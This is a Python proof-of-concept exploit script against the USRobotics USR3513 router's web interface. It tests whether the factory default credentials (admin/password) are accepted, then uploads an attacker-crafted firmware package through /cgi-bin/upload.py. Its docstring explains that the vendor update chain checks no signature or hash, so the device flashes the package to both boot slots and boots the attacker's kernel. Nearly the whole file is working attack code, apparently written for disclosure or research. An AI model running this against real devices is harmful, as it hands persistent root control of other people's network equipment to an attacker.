#!/usr/bin/env python3
"""PoC for USRobotics USR3513 (firmware 0153): install an unsigned, attacker-crafted
firmware through the web UI using the factory default credentials.

Chain exercised (all vendor code, unmodified):
  POST /cgi-bin/upload.py  (lighttpd Basic auth, shipped default admin/password)
    -> /www/pages/cgi-bin/upload.py:50   stores the body as /var/volatile/lte57xfw.zip
    -> upload.py:53-79                   only checks zip member names / declared sizes
    -> /etc/custscripts/firmup_mon.sh:40 root daemon notices the file within ~2.5 s
    -> /etc/custscripts/writefw.sh:79    unzip (CRC only), copies bzImage/initramfs/
                                         ext3/modules over both boot slots, reboots

No signature, hash or certificate is ever checked, so the device boots the attacker's
kernel + rootfs afterwards.

usage: poc_upload.py --host 192.168.10.250 [--port 443 --https --insecure]
                     [--user admin --password password] --firmware poc_fw.zip [--check-only]

--check-only stops after the login checks (no firmware is uploaded).
"""
import argparse
import base64
import hashlib
import http.client
import os
import re
import socket
import ssl
import sys
import time


def clean(html):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html.decode("utf-8", "replace"))).strip()


def request(conn, host_header, method, path, auth=None, headers=None, body=None, stream=None):
    hdrs = {"Host": host_header, "Connection": "close"}
    if auth:
        hdrs["Authorization"] = "Basic " + base64.b64encode(auth.encode()).decode()
    if headers:
        hdrs.update(headers)
    conn.connect()
    conn.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
    for k, v in hdrs.items():
        conn.putheader(k, v)
    conn.endheaders(message_body=stream)
    t0 = time.time()
    resp = http.client.HTTPResponse(conn.sock)
    resp.begin()
    data = resp.read()
    return resp, data, time.time() - t0


class Conn:
    """Minimal HTTP/1.1 client; host header mirrors the device's own address."""

    def __init__(self, a):
        self.a = a
        self.host_header = a.host_header or ("%s:%d" % (a.host, a.port) if a.port != 80 else a.host)

    def connection(self):
        if a.https:
            ctx = ssl._create_unverified_context() if a.insecure else ssl.create_default_context()
            return http.client.HTTPSConnection(a.host, a.port, timeout=a.timeout, context=ctx)
        return http.client.HTTPConnection(a.host, a.port, timeout=a.timeout)

    def call(self, method, path, auth=None, headers=None, body=None, stream=None):
        for attempt in (1, 2):
            try:
                c = self.connection()
                return request(c, self.host_header, method, path, auth, headers, body, stream)
            except (socket.error, http.client.HTTPException) as exc:
                if attempt == 2 or body is not None:
                    raise
                print("    (retry after %s)" % exc)
                time.sleep(2)

    def upload(self, path, auth, filename, filepath):
        boundary = "----B1507PoCBoundary7f3a9c"
        head = ("--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"%s\"\r\n"
                "Content-Type: application/zip\r\n\r\n" % (boundary, filename)).encode()
        tail = ("\r\n--%s--\r\n" % boundary).encode()
        total = os.path.getsize(filepath)
        length = len(head) + total + len(tail)
        headers = {"Content-Type": "multipart/form-data; boundary=%s" % boundary,
                   "Content-Length": str(length)}
        state = {"sent": 0, "t0": None}

        def chunks():
            yield head
            with open(filepath, "rb") as fh:
                while True:
                    buf = fh.read(1 << 20)
                    if not buf:
                        break
                    state["sent"] += len(buf)
                    yield buf
            yield tail

        class Stream:
            def __len__(self):
                return length

            def read(self, n=-1):
                if state["t0"] is None:
                    state["t0"] = time.time()
                try:
                    return next(gen)
                except StopIteration:
                    return b""

        gen = chunks()
        resp, data, _ = self.call("POST", path, auth, headers, stream=Stream())
        return resp, data, state["sent"], time.time() - state["t0"]


def show(tag, resp, data, limit=200):
    body = clean(data)
    print("    < %s" % resp.status)
    for h in ("Server", "WWW-Authenticate", "Content-Type", "Content-Length"):
        if resp.getheader(h):
            print("    < %s: %s" % (h, resp.getheader(h)))
    print("    body: %d bytes, sha256 %s...%s" % (
        len(data), hashlib.sha256(data).hexdigest()[:16],
        (" | " + body[:limit]) if body else ""))


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="192.168.10.250")
    ap.add_argument("--host-header", help="Host header to send (default: --host)")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--https", action="store_true", help="device default: HTTPS on 443")
    ap.add_argument("--insecure", action="store_true", help="ignore the self-signed certificate")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="password")
    ap.add_argument("--firmware", help="crafted firmware zip to install")
    ap.add_argument("--check-only", action="store_true")
    ap.add_argument("--timeout", type=float, default=900)
    a = ap.parse_args()
    a.port = a.port or (443 if a.https else 80)
    cli = Conn(a)
    print("[*] target %s://%s:%d  (USR3513 web UI)" % ("https" if a.https else "http", a.host, a.port))

    print("[1] GET /config/index.shtml without credentials")
    resp, data, _ = cli.call("GET", "/config/index.shtml")
    show("", resp, data)
    noauth = resp.status

    print("[2] GET /config/index.shtml with a wrong password (%s:wrong-password)" % a.user)
    resp, data, _ = cli.call("GET", "/config/index.shtml", auth="%s:wrong-password" % a.user)
    show("", resp, data)
    bad = resp.status

    print("[3] GET /config/index.shtml with the shipped default credentials (%s:%s)" % (a.user, a.password))
    resp, data, _ = cli.call("GET", "/config/index.shtml", auth="%s:%s" % (a.user, a.password))
    show("", resp, data)
    good = resp.status
    title = re.search(r"<title>(.*?)</title>", data.decode("utf-8", "replace"), re.S | re.I)
    if title:
        print("    page title: %s" % clean(title.group(1).encode()))

    print("\n[*] summary: no-credentials=%d, wrong-password=%d, default-credentials=%d" % (noauth, bad, good))
    if good != 200 or noauth != 401 or bad != 401:
        print("[-] unexpected result, stopping before the upload")
        sys.exit(2)
    if a.check_only or not a.firmware:
        print("[*] check-only: no firmware uploaded")
        sys.exit(0)

    print("[4] POST %s to /cgi-bin/upload.py as %s (%d bytes)" % (
        a.firmware, a.user, os.path.getsize(a.firmware)))
    resp, data, sent, secs = cli.upload("/cgi-bin/upload.py", "%s:%s" % (a.user, a.password),
                                        os.path.basename(a.firmware), a.firmware)
    show("", resp, data, limit=600)
    text = clean(data)
    msg = re.search(r"The firmware .*?complete\.", text)      # upload.py:122-123 on success
    print("    message: %s" % (msg.group(0) if msg else "(no success message in the body)"))
    print("    sent %d bytes in %.1f s (%.2f MB/s)" % (sent, secs, sent / secs / 1e6 if secs else 0))
    text = clean(data)
    if "successfully uploaded" in text:
        print("\n[+] the device accepted the crafted package; the root monitor now runs writefw.sh, which\n"
              "    extracts it onto the boot medium (/media/realroot, and /media/realroot/bootp1 when\n"
              "    that directory exists) and reboots into it - no signature or hash was ever checked.")
        sys.exit(0)
    print("\n[-] package was not accepted")
    sys.exit(1)
